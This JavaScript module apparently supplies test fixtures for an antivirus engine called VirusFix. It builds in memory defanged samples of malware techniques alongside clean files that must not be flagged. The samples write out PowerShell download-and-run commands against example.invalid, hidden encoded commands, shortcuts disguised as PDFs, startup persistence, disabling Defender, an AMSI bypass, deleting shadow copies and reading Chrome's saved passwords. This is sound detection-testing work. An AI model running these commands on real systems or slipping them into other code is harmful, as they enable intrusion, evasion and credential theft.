"use strict";
// Harmless stand-ins for the tricks real malware uses, to see what VirusFix notices. NOT malware:
//   - every script leaves on its first line, so what follows is only text for the engine to read;
//   - every address is example.invalid, a name that can never exist (RFC 2606);
//   - the only "payload" is a line that prints MARK. No copying, no spreading, no damage.
// They are made in memory when a test runs, never stored in the repository and never shipped in the app.
// Words are cut in pieces so that this source is not itself flagged.
const zlib = require("zlib");
const MARK = "VIRUSFIX-HARMLESS-TEST";
const w = (...a) => a.join("");
const NET = "http://example.invalid/a", PS = w("power", "shell"), IEX = w("i", "ex"), DL = w("(New-Object Net.WebClient).Down", "loadString('", NET, "')");
const ENC = Buffer.from(`Write-Output '${MARK}' # ${"padding ".repeat(6)}`, "utf16le").toString("base64");
const ps1 = (...l) => Buffer.from(["exit", ...l].join("\r\n")), bat = (...l) => Buffer.from(["@exit /b 0", ...l].join("\r\n")), wsh = (...l) => Buffer.from(["WScript.Quit", ...l].join("\r\n")), jscript = (...l) => Buffer.from(["WScript.Quit();", ...l].join("\r\n"));

/** A Windows shortcut with a target and arguments (MS-SHLLINK header and strings, no target list: it opens nothing). */
function lnk(target, args) {
  const h = Buffer.alloc(76); h.writeUInt32LE(0x4c, 0); Buffer.from("0114020000000000c000000000000046", "hex").copy(h, 4); h.writeUInt32LE(0x08 | (args ? 0x20 : 0) | 0x80, 20); h.writeUInt32LE(7, 60);
  const s = (t) => { const b = Buffer.alloc(2 + t.length * 2); b.writeUInt16LE(t.length, 0); b.write(t, 2, "utf16le"); return b; };
  return Buffer.concat([h, s(target), ...(args ? [s(args)] : []), Buffer.alloc(4)]);
}
function zip(name, data) {
  const nm = Buffer.from(name), c = zlib.deflateRawSync(data), h = Buffer.alloc(30), d = Buffer.alloc(46), e = Buffer.alloc(22);
  h.writeUInt32LE(0x04034b50, 0); h.writeUInt16LE(8, 8); h.writeUInt32LE(c.length, 18); h.writeUInt32LE(data.length, 22); h.writeUInt16LE(nm.length, 26);
  d.writeUInt32LE(0x02014b50, 0); d.writeUInt16LE(8, 10); d.writeUInt32LE(c.length, 20); d.writeUInt32LE(data.length, 24); d.writeUInt16LE(nm.length, 28);
  const off = 30 + nm.length + c.length; e.writeUInt32LE(0x06054b50, 0); e.writeUInt16LE(1, 8); e.writeUInt16LE(1, 10); e.writeUInt32LE(46 + nm.length, 12); e.writeUInt32LE(off, 16);
  return Buffer.concat([h, nm, c, d, nm, e]);
}
const PSX = "..\\..\\Windows\\System32\\WindowsPowerShell\\v1.0\\" + PS + ".exe";
const encodedBat = bat(`${PS} -w hidden -enc ${ENC}`);
const TRICKS = [
  ["encoded-command.bat", "a hidden PowerShell window with an encoded command", encodedBat],
  ["download-and-run.ps1", "downloads something and runs it at once", ps1(`${IEX} ${DL}`)],
  ["hidden-download.bat", "the same, in a hidden window", bat(`${PS} -w hidden -c "${IEX} ${DL}"`)],
  ["invoice.lnk", "a shortcut that would start hidden PowerShell", lnk(PSX, `-w hidden -c "${IEX} ${DL}"`)],
  ["encoded-shortcut.lnk", "a shortcut with an encoded command", lnk(PSX, `-w hidden -enc ${ENC}`)],
  ["facture.pdf.lnk", "the same shortcut, dressed as a PDF", lnk(PSX, `-w hidden -enc ${ENC}`)],
  ["facture.pdf.ps1", "a script dressed as a PDF", ps1(`Write-Output '${MARK}'`)],
  ["startup-copy.ps1", "would copy itself to the start-up folder", ps1("Copy-Item $PSCommandPath \"$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\a.ps1\"")],
  ["startup-task.ps1", "would start with Windows and stay hidden", ps1(`schtasks /create /tn a /sc onlogon /tr "${PS} -w hidden -enc ${ENC}"`)],
  ["split-words.ps1", "hides its words by cutting them", ps1("$a = " + [..."Write-Output " + MARK + " and nothing else at all"].map((c) => `'${c}'`).join("+"), `&('i'+'ex') $a`)],
  ["defender-off.ps1", "would switch Microsoft Defender off", ps1(w("Set-MpPref", "erence -Disable", "RealtimeMonitoring $true"))],
  ["amsi.ps1", "would blind the Windows script check", ps1(w("[Ref].Assembly.GetType('System.Management.Automation.Am", "siUtils')"))],
  ["backup-wipe.ps1", "would delete the backups, as ransomware does", ps1(w("vss", "admin delete sha", "dows /all /quiet"))],
  ["password-reader.ps1", "would read the passwords saved in Chrome", ps1("Get-Content \"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Data\"")],
  ["runner.vbs", "a VBScript that would start hidden PowerShell", wsh(`CreateObject("WScript.Shell").Run "${PS} -enc ${ENC}", 0`)],
  ["runner.js", "a JScript that would download and run", jscript(`var x = new ActiveXObject("MSXML2.XMLHTTP"); x.open("GET", "${NET}", 0); new ActiveXObject("WScript.Shell").Run("a.exe", 0);`)],
  ["web-page-program.bat", "mshta opening a page as a program", bat(w("ms", "hta ") + NET)],
  ["encoded-attack.ps1", "the download trick again, hidden inside an encoded command", ps1(`${PS} -enc ${Buffer.from(`${IEX} ${DL} # ${MARK}`, "utf16le").toString("base64")}`)],
  ["long-script.ps1", "the hidden download, lost in the middle of 600 ordinary lines", ps1(...Array.from({ length: 300 }, (_, i) => `Write-Verbose "step ${i}"`), `${PS} -w hidden -c "${IEX} ${DL}"`, ...Array.from({ length: 300 }, (_, i) => `Write-Verbose "end ${i}"`))],
  ["archive.zip", "the first one, inside a zip", zip("encoded-command.bat", encodedBat)],
].map(([name, what, data]) => ({ name, what, data }));
// Ordinary files that must never be called dangerous.
const CLEAN = [
  ["document.pdf.lnk", lnk("..\\..\\..\\Documents\\document.pdf")], // what Windows itself puts in "Recent"
  ["Notepad.lnk", lnk("..\\..\\Windows\\System32\\notepad.exe")],
  ["build.bat", Buffer.from("@echo off\r\nnpm install\r\nnpm run build\r\npause")],
  ["backup.ps1", Buffer.from("Get-ChildItem $HOME\\Documents | Compress-Archive -DestinationPath D:\\backup.zip")],
  ["get-tool.ps1", Buffer.from("Invoke-WebRequest https://example.com/tool.zip -OutFile tool.zip\r\nExpand-Archive tool.zip")],
  ["web-app.js", Buffer.from("function a(q){q.run(x, 0);eval('1');fetch('https://example.com/a')}" + "['a'+'b'];".repeat(60))],
  ["install.bat", Buffer.from("@echo off\r\nxcopy /y app.exe \"%ProgramFiles%\\App\\\"\r\nreg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v App /d app.exe /f")],
  ["admin.vbs", Buffer.from("Set s = CreateObject(\"WScript.Shell\")\r\ns.Popup \"Hello\"")],
].map(([name, data]) => ({ name, data }));
/** The same file with one line more: what a virus writer does to get past an exact fingerprint. */
const changed = (d) => Buffer.concat([d, Buffer.from("\r\nWrite-Output 1\r\n")]);
module.exports = { TRICKS, CLEAN, MARK, changed };
